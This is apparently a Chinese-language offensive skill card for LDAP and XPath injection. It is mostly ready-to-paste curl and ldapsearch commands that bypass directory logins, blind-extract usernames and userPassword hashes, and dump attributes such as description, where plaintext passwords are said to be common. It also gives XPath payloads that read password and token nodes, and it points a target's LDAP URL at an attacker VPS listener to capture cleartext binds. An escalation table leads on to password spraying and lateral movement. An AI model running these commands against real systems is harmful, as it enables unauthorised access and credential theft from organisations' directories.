---
name: ldap-xpath-injection
aliases: ["用户名输星号全登进去了", "xpath注入怎么打", "通讯录搜索能不能注", "目录查询报错是注入吗"]
description: >-
  登录、目录查询、XML 检索被拼进 LDAP filter 或 XPath 时用这张。触发：企业统一登录/AD 认证、
  通讯录与组织架构搜索、`username`/`uid`/`cn`/`sAMAccountName` 进目录、输入 `*` 返回全部用户、
  报错 `javax.naming.directory.InvalidSearchFilterException` / `[LDAP: error code 49]` / `Unbalanced parenthesis`；
  XPath 侧报 `XPathExpressionException` / `Invalid XPath`。产出：一条真能过认证或真能读出目录属性的请求，
  以及布尔盲注可推进的证据。
group: inject
chain_stage: ④ 注入面·拿数据与执行
absorbed:
  - LDAP 注入（filter 构造、认证绕过、盲注与属性枚举）
  - XPath 注入（布尔与结构探测、逐字符读取）
  - xpath-injection-testing / php-ldap-audit（入口与清洗绕过）
version: 1.0.0
---

# LDAP 与 XPath 注入

## 一、触发信号

- 认证走目录：登录接口对 AD/OpenLDAP 做 bind；账号是 `domain\user` 或 `user@corp.local`；存在 `ldap`/`sso`/`cas` 字样或 `/api/ldap/*` 路径。
- 通配行为：搜索框输入 `*` 返回全量用户/部门；输入 `a*` 只返回 a 开头。
- 报错指纹：`javax.naming.directory.InvalidSearchFilterException`、`LDAPException: error code 49 - Invalid Credentials`、`error code 32 - No Such Object`、`Unbalanced parenthesis`、`Bad search filter`、`ldap_search(): Search: Bad search filter`（PHP）、`XPathExpressionException`、`Invalid XPath expression`、`XPath syntax error`。
- 参数名：`username` `uid` `cn` `sn` `mail` `sAMAccountName` `filter` `searchFilter` `dn` `base` `q`；XPath 侧 `user` `name` `id` `xpath` `query` `node`。
- 返回结构像目录：条目带 `dn`、`memberOf`、`department`、`objectClass`；XML 接口返回 `//user[@name]` 形态的节点。

## 二、判据（四档）

| 档 | 门槛 | 记什么 |
|---|---|---|
| `confirmed` | LDAP：① 注入 payload 使 bind/认证通过并进入需要身份的后台（不是只 302 跳登录页），且错误口令对照失败；② 属性回显把真实目录字段（`dn`/`mail`/`department`/`memberOf`）带到页面；③ 布尔盲注：`(uid=ad*)` 与 `(uid=zz*)` 响应字节差稳定 >5% 连续 3 次，通配位右移仍成立。XPath：① `' or 1=1 or '` 使结果集从 1 条变全量；② `substring(name(/*[1]),1,1)='u'` 逐位推进 3 位以上 | 接口 + filter/XPath 原文 + 字节/条数差异 |
| `unverified` | 只有 `InvalidSearchFilterException`（输入进了 filter，但没有可控结果）；登录始终 302 但没有身份证明 | 记到点未打通 |
| `hint` | `*` 导致返回数量变化（可能只是业务模糊查询）；XPath 报语法错但拿不到真值差异 | 只进台账 |
| `false-positive` | `*` 通配来自 SQL `LIKE '%'`；登录 302 只是失败跳转；`error code 49` 是我们自己密码错 | 记排除原因 |

布尔盲注的原子是"一字之差、字节稳定"，不是"偶发不同"。三次取样是硬要求。

## 三、可直接粘贴的命令

### 3.1 基线（三次取样：状态码 + 字节 + Set-Cookie）

```bash
for i in 1 2 3; do curl -s -o /dev/null -m 15 -w 'bad %{http_code} %{size_download}\n' \
  -X POST '<TARGET>/login' -d 'username=zzz_nouser&password=zzz_nopass'; done
curl -s -i -m 15 -X POST '<TARGET>/login' -d 'username=admin&password=wrongpass' | head -20
```

### 3.2 认证绕过（filter 注入）

```bash
L() { curl -s -m 15 -o /dev/null -X POST '<TARGET>/login' --data-urlencode "username=$1" --data-urlencode "password=${2:-x}" -w '%{http_code} %{size_download}\n'; }
L '*)(uid=*))(|(uid=*'                              # 经典双条件闭合
L 'admin)(&)'                                       # 只补右括号
L '*)(|(uid=*'
L 'admin)(&(objectClass=*'
L 'admin))(|(uid=*'
L '%2a%29%28uid%3d%2a%29%29%28%7c%28uid%3d%2a'      # 前端先解一次编码的场景
L 'admin' ''                                        # 空口令 = anonymous bind
```

判据：成功时会带新 `Set-Cookie`/`SESSION`，且与 `zzz_nouser` 的响应逐字节不同；只 302 到 `/login` 是失败。

### 3.3 布尔盲注（通配定位 + 逐字符）

```bash
for f in 'a*' 'ad*' 'adm*' 'admin*' 'zz*' '*'; do
  printf '%-8s ' "$f"
  curl -s -o /dev/null -m 15 -w '%{size_download} %{http_code}\n' -X POST '<TARGET>/login' --data-urlencode "username=$f" -d 'password=x'
done
# 逐字符（用通配前缀收窄）
for c in a b c d e f g h i j k l m n o p q r s t u v w x y z 0 1 2 3 4 5 6 7 8 9; do
  printf '%-3s ' "$c"
  curl -s -o /dev/null -m 15 -w '%{size_download}\n' -X POST '<TARGET>/login' --data-urlencode "username=adm${c}*" -d 'password=x'
done
```

### 3.4 属性回显（搜到人就能读属性）

```bash
# 把 filter 拼进搜索接口
curl -s -m 15 --get --data-urlencode 'q=*)(mail=*' '<TARGET>/api/directory/search'
curl -s -m 15 --get --data-urlencode 'q=admin)(|(cn=*' '<TARGET>/api/directory/search'
# 直接点属性（有的接口支持 attrs 参数）
curl -s -m 15 '<TARGET>/api/ldap/user?uid=admin&attrs=*'
curl -s -m 15 '<TARGET>/api/ldap/user?uid=admin&attrs=cn,mail,department,memberOf,description,title,telephoneNumber'
# 用 filter 把高价值对象捞出来
curl -s -m 15 --get --data-urlencode 'q=*)(|(objectClass=computer)(objectClass=group' '<TARGET>/api/directory/search'
```

口径：`userPassword`/`unicodePwd` 读不到是正常的（AD 强制拒绝），`description`/`info`/`comment` 里常有人手工塞过口令。

### 3.5 LDAP 服务面直接打（拿到入口或匿名可绑时）

```bash
# 匿名 bind 判定
ldapsearch -x -H ldap://<TARGET>:389 -b '' -s base '(objectClass=*)' namingContexts
ldapwhoami -x -H ldap://<TARGET>:389
# 有凭据后的全量枚举
ldapsearch -x -H ldap://<TARGET>:389 -D 'cn=admin,dc=corp,dc=local' -w '<PASS>' \
  -b 'dc=corp,dc=local' '(objectClass=user)' sAMAccountName mail department description
# 找可写属性（description 常可写 → 存 payload 做二阶段）
ldapsearch -x -H ldap://<TARGET>:389 -D 'cn=admin,dc=corp,dc=local' -w '<PASS>' -b 'dc=corp,dc=local' '(objectClass=*)' | grep -i desc
# 连接串/服务地址可控时：把目标指向 <VPS> 上的假 LDAP，抓它送来的明文 bind
nc -lvvp 389                                                                                # <VPS> 侧收包（或 slapd -d 1）
curl -s -m 15 -X POST '<TARGET>/login' --data-urlencode 'username=admin' --data-urlencode 'password=Passw0rd' --data-urlencode 'ldapUrl=ldap://<VPS>:389'
curl -s -m 15 --get --data-urlencode 'ldap=ldap://<COLLAB>:389' '<TARGET>/api/login'        # 顺带判目标是否解析该域名（出网探测）
```

### 3.6 XPath 注入（布尔 + 结构 + 逐字符）

```bash
# 布尔：从 1 条到全量
curl -s -m 15 --get --data-urlencode "user=admin' or '1'='1" '<TARGET>/api/user/find'
curl -s -m 15 --get --data-urlencode "user=x' or 1=1 or '" '<TARGET>/api/user/find'
# 结构探测（节点存在性 / 名字）
curl -s -m 15 --get --data-urlencode "user=' or count(//user)>0 or '" '<TARGET>/api/user/find'
curl -s -m 15 --get --data-urlencode "user=' or name(/*[1])='users' or '" '<TARGET>/api/user/find'
# 逐字符读取（XPath 1.0 有 substring）
for c in a b c d e f g h i j k l m n o p q r s t u v w x y z; do
  printf '%-3s ' "$c"
  curl -s -o /dev/null -m 15 -w '%{size_download}\n' --get \
    --data-urlencode "user=' or substring(name(/*[1]),1,1)='$c' or '" '<TARGET>/api/user/find'
done
# 读具体节点的值（口令/令牌常放在属性里）
curl -s -m 15 --get --data-urlencode "user=' or //user[1]/password/text()='x' or '" '<TARGET>/api/user/find'
curl -s -m 15 --get --data-urlencode "user=' or string-length(//user[1]/@token)>0 or '" '<TARGET>/api/user/find'
# 报错回显型
curl -s -m 15 --get --data-urlencode "user=' or name(/*[1])='" '<TARGET>/api/user/find'
```

### 3.7 工具收口

```bash
python3 ldap_injection_scanner.py -u '<TARGET>/login' --data 'username=*&password=*' --technique B
python3 xpath_blind.py -u '<TARGET>/api/user/find?user=*' --prefix "' or substring(" --suffix " or '"
```

### 补充：hunt-ldap 的可执行细节

**先分清 AD 还是通用目录——这决定「能不能读哈希」**

| | 通用 LDAP（OpenLDAP/389-DS） | Active Directory |
|---|---|---|
| 口令属性 | `userPassword` 可能存 `{SSHA}`/`{MD5}`/`{CRYPT}`，**ACL 允许时可读** | `unicodePwd` **只写不读**，任何 search 都拿不到 |
| 哈希外带 | 可行 | 不可能（没有可读哈希属性） |
| 有用属性 | `uid`/`cn`/`mail`/`userPassword` | `sAMAccountName`/`userPrincipalName`/`memberOf`/`description`（常有人手工塞明文口令） |

`{SSHA}` 用 hashcat `-m 111`（`{SSHA256}`=1411、`{SSHA512}`=1711）；`{CRYPT}` 按 `$id$` 前缀选模式（`$1$`=500、`$6$`=1800）。报告里不要写「AD 哈希可读」。

**括号必须平衡（RFC 4515）**：目标 filter 形如 `(&(uid=USER)(userPassword=PASS))`，payload 要把**整个** filter 补成合法表达式；少一个 `)` 只是 `InvalidSearchFilterException` = 语法错，不是绕过。

```bash
# 低噪声先试：纯通配后缀
# 经典自平衡全真：
#   *)(uid=*))(|(uid=*
# AND NOT 恒真（不依赖 OR 语义）：
#   admin)(!(userPassword=ZZZ))
# C 后端 NUL 截断（把口令子句截掉）：
#   admin)(uid=*))%00
```

**盲注要建「受控 oracle」，不要拿猜值当基准**：

```bash
probe () { curl -s -o /dev/null -w '%{size_download}' -X POST 'https://<TARGET>/api/login' \
  -H 'Content-Type: application/json' -d "{\"username\":\"$1\",\"password\":\"x\"}"; }
T=$(probe 'admin)(uid=*))(|(uid=*')                      # 已知 TRUE 类
F=$(probe 'admin)(uid=NONEXIST_ZZZ))(|(uid=NONEXIST_ZZZ')  # 已知 FALSE 类
[ "$T" = "$F" ] && echo "无长度 oracle → 改用状态码/body 标记/OOB"
```

有差之后逐位取 `userPassword` 前缀：`admin)(userPassword=<PREFIX><CHAR>*))(|(uid=*`，命中时 `size == T`；`{SSHA}` 开头就是 `{`+`S`+`S`...，一看到 `{` 就知道格式对了。

**AD 枚举用「计数 oracle + 对照」**：先确认 `(sAMAccountName=zzqx_unlikely*)` 返回 ~0，再按 `a*`…`z*` 收用户名；随后直接打高价值属性：

```text
(&(sAMAccountName=*)(memberOf=*Domain Admins*))
(description=*pw*)   (description=*pass*)   (info=*pass*)
```

**XPath 没有注释语法**——引号和方括号必须自平衡，别照 SQLi 的思路塞 `--`。可直接用的取值 payload：

```text
' or '1'='1
admin' or '1'='1' or 'a'='b                       # 引号平衡的恒真
x'] | //user/* | //user[name()='x                 # 盲注：一次 dump 全部 user 节点
*[contains(name(),'pass')]                        # 节点名/属性名探测
```

**OOB 是唯一零歧义的证据**：某些 JNDI/LDAP 栈会去解析 referral，把 URL 指向 Collaborator——`(uid=*))(referral=ldap://<COLLAB>/x)`，Collaborator 收到 LDAP/DNS 命中即服务端侧证明；盲注场景优先挣这一条。

**拿到 LDAP 凭据后回头验证推断**：`ldapsearch -x -H ldap://<AD_HOST> -D 'CORP\user' -w '<PW>' -b 'dc=corp,dc=local' '(&(objectClass=user)(sAMAccountName=admin*))' sAMAccountName memberOf`。

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 目录属性（部门/邮箱/DN 结构） | 组织架构测绘、找管理员账号 | `recon` 角色、`ad-domain-attack` |
| 域内账号口令 | LDAP/RPC 枚举与横向 | `ad-attack`、`lateral-movement` |
| 用户列表（可枚举） | 口令喷洒（先看锁定策略） | `credential-attack` |
| 匿名 bind 可读全目录 | 全量 dump 与高价值属性筛 | 本卡 §3.5 |
| XPath 读到 XML 里的口令/令牌 | 复用登录 | `credential-attack` |
| 只有 filter 报错 | 记 `unverified` | `vuln-scan` |

## 五、常见假阴性

1. **`*` 返回全部就判"LDAP 注入"**：SQL 的 `LIKE '%'` 也这样；必须用不平衡括号（`)`/`)(` 组合）拿到 LDAP 特有报错才算证明过滤器语法生效。
2. **payload 被二次编码吃掉**：form body 里 `%29` 不会自动解回 `)`，要用原始 `)` 与 `%29` 两版都打。
3. **登录始终 302 就判失败**：跟失败登录逐字节比 `Location` 与 `Set-Cookie`；成功常多一个 `SESSION` 或跳转到带 `?ticket=` 的地址。
4. **`userPassword` 读不到就判"没打进去"**：AD 下 `userPassword`/`unicodePwd` 一律拒绝；改读 `description`/`info`/`sAMAccountName`/`memberOf`/`objectSid`。
5. **XPath 只测 `or 1=1`**：目标 XML 没有 `or` 语境时永远不成立；先用 `count()`/`name()` 探结构，再构造真值差异。
6. **把应用层报错当注入**：`XPathExpressionException` 可能来自我们传的空值/非法字符；判据必须是"换一个表达式结果随之变"。
7. **AD 的属性大小写**：`sAMAccountName` 写成 `samaccountname` 在部分实现里不返回；按目录 schema 的规范大小写打。

## 六、清理与留痕

- 若注入顺带做了 `add`/`modify`（有的接口会把结果写回目录），逐条删除新增条目、还原被改的 `description`/`info`。
- 枚举出的用户清单只落本机 `runs/`，不要写回目标目录的任何字段。
- 停掉扫描器与临时 LDAP 客户端；`ldapsearch` 不留缓存文件。
- 留痕 `runs/<ts>-ldap-xpath-<host>.md`：接口、filter/XPath 原文、失败与成功两组的 `size_download` 对照表、读到的属性（脱敏保存）、目录服务版本（`namingContexts`/`supportedLDAPVersion`）、三次取样数值。

## 七、与相邻卡的分工

关系型 SQL 归 `sqli`，NoSQL 归 `nosql-injection`；本卡负责 LDAP filter 与 XPath 两类查询语言注入。LDAP 作为**凭据与目录来源**之后的域内枚举、Kerberoast、横向归 `ad-attack` / `lateral-movement`；XML 解析器本身的外部实体问题归 `xxe`；只判有没有洞归 `vuln-scan`。
